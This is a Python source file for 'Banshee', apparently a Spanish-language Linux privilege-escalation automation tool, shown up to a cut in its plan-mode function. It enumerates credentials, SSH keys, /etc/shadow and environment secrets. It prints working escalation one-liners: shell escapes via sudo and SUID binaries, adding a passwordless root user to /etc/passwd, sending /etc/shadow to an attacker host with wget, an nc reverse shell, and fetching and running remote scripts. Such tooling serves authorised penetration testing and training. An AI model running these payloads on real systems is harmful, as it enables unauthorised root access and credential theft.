#!/usr/bin/env python3
"""
██████╗  █████╗ ███╗   ██╗███████╗██╗  ██╗███████╗███████╗
██╔══██╗██╔══██╗████╗  ██║██╔════╝██║  ██║██╔════╝██╔════╝
██████╔╝███████║██╔██╗ ██║███████╗███████║█████╗  █████╗
██╔══██╗██╔══██║██║╚██╗██║╚════██║██╔══██║██╔══╝  ██╔══╝
██████╔╝██║  ██║██║ ╚████║███████║██║  ██║███████╗███████╗
╚═════╝ ╚═╝  ╚═╝╚═╝  ╚═══╝╚══════╝╚═╝  ╚═╝╚══════╝╚══════╝

Linux Privilege Escalation Automation · DonTrebor1 (Hacksparr0w)
Solo para entornos controlados y autorizados.
"""

import argparse
import json
import os
import subprocess
import sys
from dataclasses import asdict, dataclass, field
from datetime import datetime
from pathlib import Path

# ─────────────────────────────────────────────────────────────────
# COLORES
# ─────────────────────────────────────────────────────────────────
class C:
    RESET  = "\033[0m"
    BOLD   = "\033[1m"
    DIM    = "\033[2m"
    GREEN  = "\033[92m"
    RED    = "\033[91m"
    YELLOW = "\033[93m"
    CYAN   = "\033[96m"
    VIOLET = "\033[95m"
    WHITE  = "\033[97m"

WIDTH = 72

# ─────────────────────────────────────────────────────────────────
# HELPERS VISUALES
# ─────────────────────────────────────────────────────────────────
def banner():
    print(f"""{C.VIOLET}{C.BOLD}
██████╗  █████╗ ███╗   ██╗███████╗██╗  ██╗███████╗███████╗
██╔══██╗██╔══██╗████╗  ██║██╔════╝██║  ██║██╔════╝██╔════╝
██████╔╝███████║██╔██╗ ██║███████╗███████║█████╗  █████╗
██╔══██╗██╔══██║██║╚██╗██║╚════██║██╔══██║██╔══╝  ██╔══╝
██████╔╝██║  ██║██║ ╚████║███████║██║  ██║███████╗███████╗
╚═════╝ ╚═╝  ╚═╝╚═╝  ╚═══╝╚══════╝╚═╝  ╚═╝╚══════╝╚══════╝{C.RESET}
{C.DIM}  Linux Privilege Escalation Automation · DonTrebor1 (Hacksparr0w){C.RESET}
{C.DIM}  Solo para entornos controlados y autorizados.{C.RESET}
""")

def phase_header(number: int, title: str):
    line = "─" * WIDTH
    print(f"\n{C.VIOLET}{line}{C.RESET}")
    print(f"{C.VIOLET}{C.BOLD}  FASE {number:02d}  ·  {title.upper()}{C.RESET}")
    print(f"{C.VIOLET}{line}{C.RESET}")

def cmd_box(cmd: str):
    print(f"\n  {C.DIM}┌─ CMD {'─' * (WIDTH - 8)}┐{C.RESET}")
    words = cmd.split()
    line = ""
    for word in words:
        if len(line) + len(word) > WIDTH - 6:
            print(f"  {C.DIM}│{C.RESET}  {C.WHITE}{line}{C.RESET}")
            line = word + " "
        else:
            line += word + " "
    if line.strip():
        print(f"  {C.DIM}│{C.RESET}  {C.WHITE}{line.strip()}{C.RESET}")
    print(f"  {C.DIM}└{'─' * (WIDTH - 4)}┘{C.RESET}\n")

def finding(msg: str):
    print(f"\n  {C.GREEN}{C.BOLD}╔══ FINDING {'═' * (WIDTH - 14)}╗{C.RESET}")
    print(f"  {C.GREEN}{C.BOLD}║{C.RESET}  ✔  {msg}")
    print(f"  {C.GREEN}{C.BOLD}╚{'═' * (WIDTH - 4)}╝{C.RESET}\n")

def alert(severity: str, msg: str, exploit: str = ""):
    colors = {"CRÍTICO": C.RED, "ALTO": C.RED, "MEDIO": C.YELLOW, "BAJO": C.CYAN}
    color = colors.get(severity, C.YELLOW)
    print(f"\n  {color}{C.BOLD}╔══ [{severity}] {'═' * (WIDTH - 10 - len(severity))}╗{C.RESET}")
    print(f"  {color}{C.BOLD}║{C.RESET}  ⚠  {msg}")
    if exploit:
        print(f"  {color}{C.BOLD}║{C.RESET}  {C.DIM}→{C.RESET}  {C.WHITE}{exploit}{C.RESET}")
    print(f"  {color}{C.BOLD}╚{'═' * (WIDTH - 4)}╝{C.RESET}\n")

def info(msg: str):
    ts = datetime.now().strftime("%H:%M:%S")
    print(f"  {C.DIM}{ts}{C.RESET}  {C.CYAN}·{C.RESET}  {msg}")

def warn(msg: str):
    ts = datetime.now().strftime("%H:%M:%S")
    print(f"  {C.DIM}{ts}{C.RESET}  {C.YELLOW}!{C.RESET}  {msg}")

def ok(msg: str):
    ts = datetime.now().strftime("%H:%M:%S")
    print(f"  {C.DIM}{ts}{C.RESET}  {C.GREEN}✔{C.RESET}  {msg}")

def section_end():
    print(f"  {C.DIM}{'─' * WIDTH}{C.RESET}")

def run_cmd(cmd: str, timeout: int = 30) -> str:
    """Ejecuta un comando y devuelve su output."""
    try:
        result = subprocess.run(
            cmd, shell=True, capture_output=True,
            text=True, timeout=timeout
        )
        return (result.stdout + result.stderr).strip()
    except subprocess.TimeoutExpired:
        return ""
    except Exception:
        return ""

def save_output(content: str, filename: str, output_dir: str):
    path = Path(output_dir) / filename
    with open(path, "a") as f:
        f.write(f"\n# [{datetime.now().isoformat()}]\n")
        f.write(content + "\n")

# ─────────────────────────────────────────────────────────────────
# CONTEXTO
# ─────────────────────────────────────────────────────────────────
@dataclass
class BansheeContext:
    output_dir:   str  = ""
    start_time:   str  = field(default_factory=lambda: datetime.now().isoformat())
    current_user: str  = ""
    hostname:     str  = ""
    kernel:       str  = ""
    os_info:      str  = ""
    findings:     list = field(default_factory=list)
    phases_done:  list = field(default_factory=list)

    def save(self):
        path = Path(self.output_dir) / "banshee_state.json"
        with open(path, "w") as f:
            json.dump(asdict(self), f, indent=2)

    @classmethod
    def load(cls, path: str) -> "BansheeContext":
        with open(path) as f:
            data = json.load(f)
        return cls(**data)

    def add_finding(self, severity: str, category: str, detail: str, exploit: str = ""):
        self.findings.append({
            "severity": severity,
            "category": category,
            "detail":   detail,
            "exploit":  exploit,
        })

# ─────────────────────────────────────────────────────────────────
# BANSHEE CHAIN
# ─────────────────────────────────────────────────────────────────
class BansheeChain:
    def __init__(self, ctx: BansheeContext):
        self.ctx = ctx

    def _run(self, cmd: str, filename: str, timeout: int = 30) -> str:
        cmd_box(cmd)
        out = run_cmd(cmd, timeout)
        save_output(out, filename, self.ctx.output_dir)
        return out

    # ── FASE 1: Información del sistema ──────────────────────────
    def phase_sysinfo(self):
        phase_header(1, "Información del sistema")
        info("Recopilando información básica del sistema...")

        # Usuario actual
        out = run_cmd("whoami && id")
        self.ctx.current_user = out.splitlines()[0].strip() if out else "unknown"
        cmd_box("whoami && id")
        print(f"      {C.CYAN}→{C.RESET}  {out}\n")
        save_output(out, "sysinfo.txt", self.ctx.output_dir)

        # Hostname
        out_host = run_cmd("hostname")
        self.ctx.hostname = out_host.strip()
        ok(f"Hostname: {self.ctx.hostname}")

        # Kernel
        out_kernel = self._run("uname -a", "sysinfo.txt")
        self.ctx.kernel = out_kernel.strip()
        ok(f"Kernel: {C.YELLOW}{out_kernel.strip()}{C.RESET}")

        # Versión OS
        out_os = self._run("cat /etc/os-release 2>/dev/null || cat /etc/issue", "sysinfo.txt")
        self.ctx.os_info = out_os[:200]
        for line in out_os.splitlines()[:5]:
            if line.strip() and "=" in line:
                print(f"      {C.DIM}→{C.RESET}  {line.strip()}")

        # Variables de entorno interesantes
        out_env = self._run("env 2>/dev/null | grep -iE 'pass|secret|key|token|api' | head -20", "sysinfo.txt")
        if out_env.strip():
            finding("Variables de entorno con posibles credenciales")
            for line in out_env.splitlines()[:5]:
                print(f"      {C.GREEN}→{C.RESET}  {line.strip()}")
            self.ctx.add_finding("ALTO", "ENV", "Credenciales en variables de entorno", "Revisar sysinfo.txt")

        # Usuarios del sistema
        out_users = self._run("cat /etc/passwd | grep -v nologin | grep -v false | grep sh", "sysinfo.txt")
        if out_users.strip():
            ok(f"Usuarios con shell:")
            for line in out_users.splitlines():
                print(f"      {C.CYAN}→{C.RESET}  {line.strip()}")

        section_end()
        self.ctx.phases_done.append("sysinfo")
        self.ctx.save()

    # ── FASE 2: sudo ─────────────────────────────────────────────
    def phase_sudo(self):
        phase_header(2, "Permisos sudo")
        info("Comprobando permisos sudo...")

        out = self._run("sudo -l 2>/dev/null", "sudo.txt", timeout=10)

        if "NOPASSWD" in out:
            finding("sudo NOPASSWD detectado")
            for line in out.splitlines():
                if "NOPASSWD" in line:
                    print(f"      {C.GREEN}→{C.RESET}  {line.strip()}")

            # Detectar binarios conocidos en GTFOBins
            gtfo_bins = {
                "vim":      "sudo vim -c ':!/bin/bash'",
                "vi":       "sudo vi -c ':!/bin/bash'",
                "nano":     "sudo nano → ^R^X → reset; bash 1>&0 2>&0",
                "less":     "sudo less /etc/passwd → !/bin/bash",
                "man":      "sudo man man → !/bin/bash",
                "find":     "sudo find . -exec /bin/bash \\;",
                "awk":      "sudo awk 'BEGIN {system(\"/bin/bash\")}'",
                "python":   "sudo python -c 'import os; os.system(\"/bin/bash\")'",
                "python3":  "sudo python3 -c 'import os; os.system(\"/bin/bash\")'",
                "perl":     "sudo perl -e 'exec \"/bin/bash\";'",
                "ruby":     "sudo ruby -e 'exec \"/bin/bash\"'",
                "lua":      "sudo lua -e 'os.execute(\"/bin/bash\")'",
                "nmap":     "echo 'os.execute(\"/bin/bash\")' > /tmp/shell.nse && sudo nmap --script=/tmp/shell.nse",
                "wget":     "sudo wget --post-file=/etc/shadow <ATTACKER>:<PORT>",
                "curl":     "sudo curl file:///etc/shadow",
                "tar":      "sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/bash",
                "zip":      "sudo zip /tmp/nothing /etc/passwd -T -TT '/bin/bash #'",
                "gcc":      "sudo gcc -wrapper /bin/bash,-s .",
                "docker":   "sudo docker run -v /:/mnt --rm -it alpine chroot /mnt sh",
                "cp":       "sudo cp /bin/bash /tmp/rootbash && sudo chmod +s /tmp/rootbash && /tmp/rootbash -p",
                "cat":      "sudo cat /etc/shadow",
                "env":      "sudo env /bin/bash",
                "strace":   "sudo strace -o /dev/null /bin/bash",
                "bash":     "sudo bash",
                "sh":       "sudo sh",
                "dash":     "sudo dash",
                "nc":       "sudo nc -e /bin/bash <ATTACKER> <PORT>",
                "tcpdump":  "echo 'import os; os.system(\"/bin/bash\")' > /tmp/x.py && sudo tcpdump -ln -i lo -w /dev/null -W 1 -G 1 -z /tmp/x.py",
                "git":      "sudo git -p help config → !/bin/bash",
                "ftp":      "sudo ftp → !/bin/bash",
                "php":      "sudo php -r 'system(\"/bin/bash\");'",
                "node":     "sudo node -e 'require(\"child_process\").spawn(\"/bin/bash\",{stdio:[0,1,2]})'",
                "mysql":    "sudo mysql -e '\\! /bin/bash'",
                "passwd":   "sudo passwd root → cambiar contraseña de root",
                "tee":      "echo 'root2::0:0:root:/root:/bin/bash' | sudo tee -a /etc/passwd",
            }

            for binary, exploit in gtfo_bins.items():
                if binary in out.lower():
                    alert("CRÍTICO", f"sudo {binary} → GTFOBins exploit disponible", exploit)
                    self.ctx.add_finding("CRÍTICO", "SUDO", f"sudo {binary} sin contraseña", exploit)

        elif "not allowed" in out.lower() or out.strip() == "":
            info("Sin permisos sudo relevantes")
        else:
            ok(f"sudo -l output:")
            for line in out.splitlines()[:10]:
                print(f"      {C.DIM}→{C.RESET}  {line.strip()}")

        # sudo con LD_PRELOAD
        if "LD_PRELOAD" in out:
            alert("CRÍTICO", "sudo preserva LD_PRELOAD → privesc via shared library",
                  "gcc -fPIC -shared -o /tmp/evil.so evil.c -nostartfiles && sudo LD_PRELOAD=/tmp/evil.so <cmd>")
            self.ctx.add_finding("CRÍTICO", "SUDO_LD_PRELOAD", "LD_PRELOAD preservado en sudo",
                                  "Shared library injection")

        section_end()
        self.ctx.phases_done.append("sudo")
        self.ctx.save()

    # ── FASE 3: SUID / SGID ──────────────────────────────────────
    def phase_suid(self):
        phase_header(3, "Binarios SUID / SGID")
        info("Buscando binarios con bit SUID/SGID...")

        out_suid = self._run(
            "find / -perm -4000 -type f 2>/dev/null | sort",
            "suid.txt", timeout=60
        )
        out_sgid = self._run(
            "find / -perm -2000 -type f 2>/dev/null | sort",
            "suid.txt", timeout=60
        )

        # Binarios SUID conocidos como explotables
        dangerous_suids = {
            "/usr/bin/python":   "python -c 'import os; os.setuid(0); os.system(\"/bin/bash\")'",
            "/usr/bin/python3":  "python3 -c 'import os; os.setuid(0); os.system(\"/bin/bash\")'",
            "/usr/bin/perl":     "perl -e 'use POSIX; setuid(0); exec \"/bin/bash\";'",
            "/usr/bin/ruby":     "ruby -e 'Process::Sys.setuid(0); exec \"/bin/bash\"'",
            "/usr/bin/find":     "find . -exec /bin/bash -p \\;",
            "/usr/bin/vim":      "vim -c ':py3 import os; os.setuid(0); os.execl(\"/bin/sh\",\"sh\",\"-p\")'",
            "/usr/bin/vi":       "vi → :set shell=/bin/bash → :shell",
            "/usr/bin/nmap":     "nmap --interactive → !sh",
            "/usr/bin/less":     "less /etc/passwd → !/bin/bash",
            "/usr/bin/more":     "more /etc/passwd → !/bin/bash",
            "/usr/bin/man":      "man man → !/bin/bash",
            "/usr/bin/awk":      "awk 'BEGIN {setuid(0); system(\"/bin/bash\")}'",
            "/usr/bin/wget":     "wget --post-file=/etc/shadow <ATTACKER>",
            "/usr/bin/curl":     "curl file:///etc/shadow",
            "/usr/bin/tclsh":    "tclsh → exec /bin/bash -p",
            "/usr/bin/node":     "node -e 'process.setuid(0); require(\"child_process\").spawn(\"/bin/bash\",{stdio:[0,1,2]})'",
            "/usr/bin/php":      "php -r 'posix_setuid(0); system(\"/bin/bash\");'",
            "/usr/bin/env":      "env /bin/bash -p",
            "/bin/bash":         "/bin/bash -p  (bash con SUID → shell de root directa)",
            "/bin/sh":           "/bin/sh -p",
            "/usr/bin/cp":       "cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash && /tmp/rootbash -p",
            "/usr/bin/mv":       "mv /etc/passwd /etc/passwd.bak && cp /tmp/passwd /etc/passwd",
            "/usr/bin/dd":       "dd if=/etc/shadow",
            "/usr/bin/tee":      "echo 'root2::0:0::/root:/bin/bash' | tee -a /etc/passwd",
            "/usr/sbin/pkexec":  "Vulnerable a PwnKit (CVE-2021-4034) — usar exploit público",
            "/usr/bin/pkexec":   "Vulnerable a PwnKit (CVE-2021-4034) — usar exploit público",
        }

        found_suids = []
        for line in (out_suid + "\n" + out_sgid).splitlines():
            binary = line.strip()
            if binary in dangerous_suids:
                found_suids.append(binary)
                alert("CRÍTICO", f"SUID peligroso: {binary}", dangerous_suids[binary])
                self.ctx.add_finding("CRÍTICO", "SUID", f"SUID peligroso: {binary}", dangerous_suids[binary])

        if not found_suids:
            info("Sin SUIDs peligrosos conocidos — revisar suid.txt manualmente")
            if out_suid.strip():
                ok(f"SUIDs encontrados (no en lista peligrosa):")
                for line in out_suid.splitlines()[:10]:
                    print(f"      {C.DIM}→{C.RESET}  {line.strip()}")

        section_end()
        self.ctx.phases_done.append("suid")
        self.ctx.save()

    # ── FASE 4: Capabilities ─────────────────────────────────────
    def phase_capabilities(self):
        phase_header(4, "Linux Capabilities")
        info("Buscando capabilities peligrosas...")

        out = self._run("getcap -r / 2>/dev/null", "capabilities.txt", timeout=60)

        dangerous_caps = {
            "cap_setuid":  ("CRÍTICO", "Escalada directa a root via setuid(0)",
                            "python3 -c 'import os; os.setcap(0,0); os.system(\"/bin/bash\")'"),
            "cap_setgid":  ("ALTO",    "Escalada de grupo",
                            "Modificar GID para acceder a archivos restringidos"),
            "cap_net_raw": ("MEDIO",   "Captura de tráfico de red",
                            "tcpdump -i any -w /tmp/capture.pcap"),
            "cap_dac_read_search": ("ALTO", "Leer cualquier archivo del sistema",
                            "python3 -c 'import ctypes; ...' o usar openssl"),
            "cap_sys_admin": ("CRÍTICO", "Capability casi equivalente a root",
                              "Múltiples vectores — revisar HackTricks"),
            "cap_sys_ptrace": ("ALTO",  "Inyección en procesos de otros usuarios",
                               "Inyectar shellcode en proceso root via ptrace"),
            "cap_chown":   ("ALTO",    "Cambiar propietario de cualquier archivo",
                            "chown $USER /etc/passwd && editar /etc/passwd"),
            "cap_fowner":  ("ALTO",    "Ignorar restricciones de permisos de archivo",
                            "Modificar archivos protegidos directamente"),
        }

        found = False
        for line in out.splitlines():
            line = line.strip()
            if not line:
                continue
            print(f"      {C.YELLOW}→{C.RESET}  {line}")
            for cap, (severity, desc, exploit) in dangerous_caps.items():
                if cap in line:
                    found = True
                    alert(severity, f"{line} — {desc}", exploit)
                    self.ctx.add_finding(severity, "CAPABILITY", line, exploit)

        if not found and not out.strip():
            info("Sin capabilities peligrosas detectadas")

        section_end()
        self.ctx.phases_done.append("capabilities")
        self.ctx.save()

    # ── FASE 5: Cron jobs ─────────────────────────────────────────
    def phase_cron(self):
        phase_header(5, "Cron jobs")
        info("Buscando tareas programadas explotables...")

        sources = [
            "cat /etc/crontab 2>/dev/null",
            "ls -la /etc/cron* 2>/dev/null",
            "cat /etc/cron.d/* 2>/dev/null",
            "crontab -l 2>/dev/null",
            "cat /var/spool/cron/crontabs/* 2>/dev/null",
        ]

        all_output = ""
        for cmd in sources:
            out = self._run(cmd, "cron.txt", timeout=10)
            all_output += out + "\n"

        # Buscar scripts ejecutados por cron que sean escribibles
        scripts = []
        for line in all_output.splitlines():
            line = line.strip()
            if line and not line.startswith("#"):
                parts = line.split()
                for part in parts:
                    if part.startswith("/") and ("sh" in part or "py" in part or "pl" in part or "rb" in part):
                        scripts.append(part)

        for script in list(set(scripts)):
            check = run_cmd(f"ls -la {script} 2>/dev/null")
            if check and ("rwx" in check or "rw-" in check):
                writable = run_cmd(f"test -w {script} && echo WRITABLE")
                if "WRITABLE" in writable:
                    alert("CRÍTICO", f"Script de cron escribible: {script}",
                          f"echo '#!/bin/bash\\ncp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash' > {script}")
                    self.ctx.add_finding("CRÍTICO", "CRON", f"Cron script escribible: {script}",
                                          f"Inyectar payload en {script}")

        # pspy para crons ocultos
        info("Tip: usar pspy64 para detectar crons que no aparecen en crontab:")
        print(f"      {C.DIM}→{C.RESET}  wget https://github.com/DominicBreuker/pspy/releases/latest/download/pspy64")
        print(f"      {C.DIM}→{C.RESET}  chmod +x pspy64 && ./pspy64")

        if not scripts:
            info("Sin cron jobs con scripts detectados automáticamente")
            info("Revisar cron.txt manualmente")

        section_end()
        self.ctx.phases_done.append("cron")
        self.ctx.save()

    # ── FASE 6: Archivos y permisos ───────────────────────────────
    def phase_files(self):
        phase_header(6, "Archivos sensibles y permisos")
        info("Buscando archivos con información sensible...")

        checks = [
            ("Archivos escribibles en /etc",
             "find /etc -writable -type f 2>/dev/null",
             "CRÍTICO", "Archivo /etc escribible",
             "Modificar /etc/passwd o /etc/sudoers directamente"),

            ("Claves SSH privadas",
             "find / -name 'id_rsa' -o -name 'id_ecdsa' -o -name 'id_ed25519' 2>/dev/null | head -10",
             "ALTO", "Clave SSH privada encontrada",
             "ssh -i <key> user@host"),

            ("Archivos .bash_history con credenciales",
             "find /home /root -name '.bash_history' -readable 2>/dev/null -exec grep -l 'pass\\|ssh\\|mysql\\|ftp' {} \\;",
             "ALTO", "Historia de bash con posibles credenciales",
             "cat /home/*/.bash_history"),

            ("Archivos de configuración con contraseñas",
             "find / -name '*.conf' -o -name '*.config' -o -name '*.cfg' 2>/dev/null | xargs grep -l 'password\\|passwd\\|secret\\|api_key' 2>/dev/null | head -10",
             "ALTO", "Archivo de configuración con credenciales",
             "Revisar archivos listados en files.txt"),

            ("Backups accesibles",
             "find / -name '*.bak' -o -name '*.backup' -o -name '*.old' 2>/dev/null | grep -v proc | head -10",
             "MEDIO", "Archivos de backup encontrados",
             "Revisar contenido — pueden contener credenciales"),

            ("Bases de datos SQLite accesibles",
             "find / -name '*.db' -o -name '*.sqlite' -o -name '*.sqlite3' 2>/dev/null | grep -v proc | head -10",
             "MEDIO", "Base de datos SQLite encontrada",
             "sqlite3 <archivo>.db '.tables' y '.dump'"),
        ]

        for desc, cmd, severity, finding_msg, exploit in checks:
            info(f"Buscando: {desc}...")
            out = self._run(cmd, "files.txt", timeout=30)
            if out.strip():
                alert(severity, f"{finding_msg}:", exploit)
                for line in out.splitlines()[:5]:
                    print(f"      {C.GREEN}→{C.RESET}  {line.strip()}")
                self.ctx.add_finding(severity, "FILES", finding_msg, exploit)

        # /etc/passwd escribible
        passwd_write = run_cmd("test -w /etc/passwd && echo WRITABLE")
        if "WRITABLE" in passwd_write:
            alert("CRÍTICO", "/etc/passwd es ESCRIBIBLE — añadir usuario root",
                  "echo 'hacker::0:0:root:/root:/bin/bash' >> /etc/passwd && su hacker")
            self.ctx.add_finding("CRÍTICO", "FILES", "/etc/passwd escribible",
                                  "echo 'hacker::0:0::/root:/bin/bash' >> /etc/passwd")

        # /etc/shadow legible
        shadow_read = run_cmd("test -r /etc/shadow && echo READABLE")
        if "READABLE" in shadow_read:
            alert("CRÍTICO", "/etc/shadow es LEGIBLE — extraer hashes",
                  "cat /etc/shadow && unshadow /etc/passwd /etc/shadow > hashes.txt && hashcat -m 1800 hashes.txt rockyou.txt")
            self.ctx.add_finding("CRÍTICO", "FILES", "/etc/shadow legible",
                                  "unshadow + hashcat -m 1800")

        section_end()
        self.ctx.phases_done.append("files")
        self.ctx.save()

    # ── FASE 7: Kernel exploits ───────────────────────────────────
    def phase_kernel(self):
        phase_header(7, "Kernel — Exploits conocidos")
        info("Analizando versión del kernel...")

        kernel_raw = run_cmd("uname -r")
        cmd_box("uname -r")
        print(f"      {C.YELLOW}→{C.RESET}  {kernel_raw}\n")

        try:
            parts = kernel_raw.split("-")[0].split(".")
            major = int(parts[0]) if len(parts) > 0 else 0
            minor = int(parts[1]) if len(parts) > 1 else 0
            patch = int(parts[2]) if len(parts) > 2 else 0
            version = (major, minor, patch)
        except (ValueError, IndexError):
            version = (0, 0, 0)
            warn("No se pudo parsear la versión del kernel")

        known_exploits = [
            ((5, 8,  0), (5, 16, 10), "Dirty Pipe",    "CVE-2022-0847",
             "https://github.com/AlexisAhmed/CVE-2022-0847-DirtyPipe-Exploits"),
            ((2, 6, 22), (5,  9,  0), "Dirty COW",     "CVE-2016-5195",
             "https://github.com/dirtycow/dirtycow.github.io"),
            ((3, 0,  0), (3, 13,  0), "overlayfs",     "CVE-2015-1328",
             "https://www.exploit-db.com/exploits/37292"),
            ((4, 3,  0), (4, 5,  0), "af_packet",     "CVE-2016-8655",
             "https://www.exploit-db.com/exploits/40871"),
            ((5, 4,  0), (5, 10, 0), "PwnKit pkexec", "CVE-2021-4034",
             "https://github.com/ly4k/PwnKit"),
        ]

        found_kernel = False
        for (min_ver, max_ver, name, cve, url) in known_exploits:
            if min_ver <= version < max_ver:
                found_kernel = True
                alert("ALTO", f"Kernel potencialmente vulnerable a {name} ({cve})", url)
                self.ctx.add_finding("ALTO", "KERNEL", f"{name} {cve}", url)

        if not found_kernel:
            info(f"Kernel {kernel_raw} no coincide con exploits conocidos en la lista")

        # linux-exploit-suggester
        les_path = run_cmd("which linux-exploit-suggester 2>/dev/null || which les 2>/dev/null")
        if les_path.strip():
            info("linux-exploit-suggester detectado — ejecutando...")
            out_les = self._run(f"{les_path.strip()} 2>/dev/null", "kernel.txt", timeout=60)
            if out_les.strip():
                ok("Sugerencias de linux-exploit-suggester:")
                for line in out_les.splitlines()[:15]:
                    if "[+]" in line or "CVE" in line:
                        print(f"      {C.GREEN}→{C.RESET}  {line.strip()}")
        else:
            info("linux-exploit-suggester no instalado. Sugerencia:")
            print(f"      {C.DIM}→{C.RESET}  wget https://raw.githubusercontent.com/mzet-/linux-exploit-suggester/master/linux-exploit-suggester.sh -O les.sh && bash les.sh")

        section_end()
        self.ctx.phases_done.append("kernel")
        self.ctx.save()

    # ── FASE 8: Servicios y puertos internos ──────────────────────
    def phase_services(self):
        phase_header(8, "Servicios internos y puertos")
        info("Buscando servicios corriendo localmente...")

        out_ss = self._run("ss -tlnp 2>/dev/null || netstat -tlnp 2>/dev/null", "services.txt", timeout=15)
        out_ps = self._run("ps aux 2>/dev/null", "services.txt", timeout=15)

        # Puertos solo accesibles localmente
        local_ports = []
        for line in out_ss.splitlines():
            if "127.0.0.1" in line or "::1" in line:
                parts = line.split()
                for part in parts:
                    if ":" in part:
                        try:
                            port = int(part.split(":")[-1])
                            local_ports.append(port)
                        except ValueError:
                            pass

        if local_ports:
            finding(f"Puertos solo accesibles localmente: {list(set(local_ports))}")
            for port in list(set(local_ports))[:10]:
                print(f"      {C.GREEN}→{C.RESET}  Puerto {C.BOLD}{port}{C.RESET} (solo local)")

            interesting = [3306, 5432, 6379, 27017, 8080, 8443, 9200, 5900]
            for port in list(set(local_ports)):
                if port in interesting:
                    services_map = {
                        3306: "MySQL — probar credenciales por defecto o vacías",
                        5432: "PostgreSQL — probar credenciales por defecto",
                        6379: "Redis — acceso sin autenticación frecuente",
                        27017: "MongoDB — acceso sin autenticación frecuente",
                        8080: "HTTP alternativo — explorar con curl",
                        8443: "HTTPS alternativo — explorar con curl -k",
                        9200: "Elasticsearch — API REST sin auth frecuente",
                        5900: "VNC — probar contraseñas por defecto",
                    }
                    alert("MEDIO", f"Puerto local {port}: {services_map.get(port, 'servicio interesante')}",
                          f"curl -s http://127.0.0.1:{port}/ 2>/dev/null")
                    self.ctx.add_finding("MEDIO", "SERVICES", f"Puerto local {port}", f"curl http://127.0.0.1:{port}")

        # Procesos corriendo como root
        root_procs = []
        for line in out_ps.splitlines():
            if line.startswith("root") and "/usr/sbin" not in line:
                root_procs.append(line[:100])

        if root_procs:
            ok(f"Procesos corriendo como root ({len(root_procs)}) — revisar services.txt")

        section_end()
        self.ctx.phases_done.append("services")
        self.ctx.save()

    # ── FASE 9: Docker / LXD / contenedores ──────────────────────
    def phase_containers(self):
        phase_header(9, "Docker / LXD / contenedores")
        info("Comprobando pertenencia a grupos de contenedores...")

        # Grupos del usuario actual
        out_groups = run_cmd("id")
        cmd_box("id")
        print(f"      {C.CYAN}→{C.RESET}  {out_groups}\n")

        if "docker" in out_groups:
            alert("CRÍTICO", "Usuario en grupo docker → escalada directa a root",
                  "docker run -v /:/mnt --rm -it alpine chroot /mnt sh")
            self.ctx.add_finding("CRÍTICO", "DOCKER", "Grupo docker",
                                  "docker run -v /:/mnt --rm -it alpine chroot /mnt sh")

        if "lxd" in out_groups or "lxc" in out_groups:
            alert("CRÍTICO", "Usuario en grupo lxd/lxc → escalada a root via container mount",
                  "https://github.com/initstring/lxd_root")
            self.ctx.add_finding("CRÍTICO", "LXD", "Grupo lxd/lxc",
                                  "lxd_root exploit")

        if "disk" in out_groups:
            alert("ALTO", "Usuario en grupo disk → acceso de lectura/escritura a dispositivos",
                  "debugfs /dev/sda1 → leer archivos del sistema directamente")
            self.ctx.add_finding("ALTO", "DISK", "Grupo disk",
                                  "debugfs /dev/sda1")

        if "adm" in out_groups:
            finding("Grupo adm → acceso a logs del sistema (/var/log/)")
            self.ctx.add_finding("BAJO", "ADM", "Grupo adm — logs accesibles",
                                  "cat /var/log/auth.log | grep -i pass")

        # ¿Estamos dentro de un contenedor?
        in_docker = run_cmd("cat /.dockerenv 2>/dev/null")
        in_cgroup = run_cmd("cat /proc/1/cgroup 2>/dev/null | grep -i docker | head -1")
        if in_docker or in_cgroup:
            warn("Parece que estamos DENTRO de un contenedor")
            info("Buscar escapada de contenedor — revisar: https://book.hacktricks.xyz/linux-hardening/privilege-escalation/docker-security/docker-breakout")

        section_end()
        self.ctx.phases_done.append("containers")
        self.ctx.save()

    # ── FASE 10: Resumen final ────────────────────────────────────
    def phase_summary(self):
        line = "═" * WIDTH
        print(f"\n{C.VIOLET}{C.BOLD}{line}{C.RESET}")
        print(f"{C.VIOLET}{C.BOLD}  BANSHEE — RESUMEN DE PRIVILEGE ESCALATION{C.RESET}")
        print(f"{C.VIOLET}{C.BOLD}{line}{C.RESET}\n")

        print(f"  {C.DIM}Sistema:{C.RESET}  {self.ctx.hostname} — {self.ctx.kernel[:60]}")
        print(f"  {C.DIM}Usuario:{C.RESET}  {self.ctx.current_user}\n")

        if not self.ctx.findings:
            warn("Sin vectores de escalada detectados automáticamente.")
            info("Pasos manuales recomendados:")
            print(f"      {C.DIM}→{C.RESET}  Revisar archivos en output_dir")
            print(f"      {C.DIM}→{C.RESET}  Lanzar LinPEAS para segunda opinión")
            print(f"      {C.DIM}→{C.RESET}  Revisar NFS: showmount -e <host>")
            print(f"      {C.DIM}→{C.RESET}  Buscar contraseñas hardcodeadas: grep -r 'password' /var/www 2>/dev/null")
        else:
            # Ordenar por severidad
            order = {"CRÍTICO": 0, "ALTO": 1, "MEDIO": 2, "BAJO": 3}
            sorted_findings = sorted(
                self.ctx.findings,
                key=lambda x: order.get(x["severity"], 4)
            )

            colors = {"CRÍTICO": C.RED, "ALTO": C.RED, "MEDIO": C.YELLOW, "BAJO": C.CYAN}

            for f in sorted_findings:
                color = colors.get(f["severity"], C.DIM)
                print(f"  {color}{C.BOLD}[{f['severity']}]{C.RESET}  {f['category']}  —  {f['detail']}")
                if f.get("exploit"):
                    print(f"  {C.DIM}           → {f['exploit']}{C.RESET}")
                print()

        print(f"  {C.DIM}Output completo en: {Path(self.ctx.output_dir).resolve()}{C.RESET}")
        print(f"  {C.DIM}Reanudar con: python3 banshee.py --resume {self.ctx.output_dir}/banshee_state.json{C.RESET}")
        print(f"\n{C.VIOLET}{C.BOLD}{line}{C.RESET}\n")

        self.ctx.phases_done.append("summary")
        self.ctx.save()

# ─────────────────────────────────────────────────────────────────
# MODO PLAN
# ─────────────────────────────────────────────────────────────────
def run_plan_mode():
    line = "─" * WIDTH
    print(f"\n{C.VIOLET}{C.BOLD}{line}{C.RESET}")
    print(f"{C.VIOLET}{C.BOLD}  BANSHEE — PLAN DE PRIVESC (sin ejecución){C.RESET}")
    print(f"{C.VIOLET}{C.BOLD}{line}{C.RESET}")

    phases = [
        ("01", "Información del sistema", "whoami, id, uname -a, /etc/passwd, variables de entorno"),
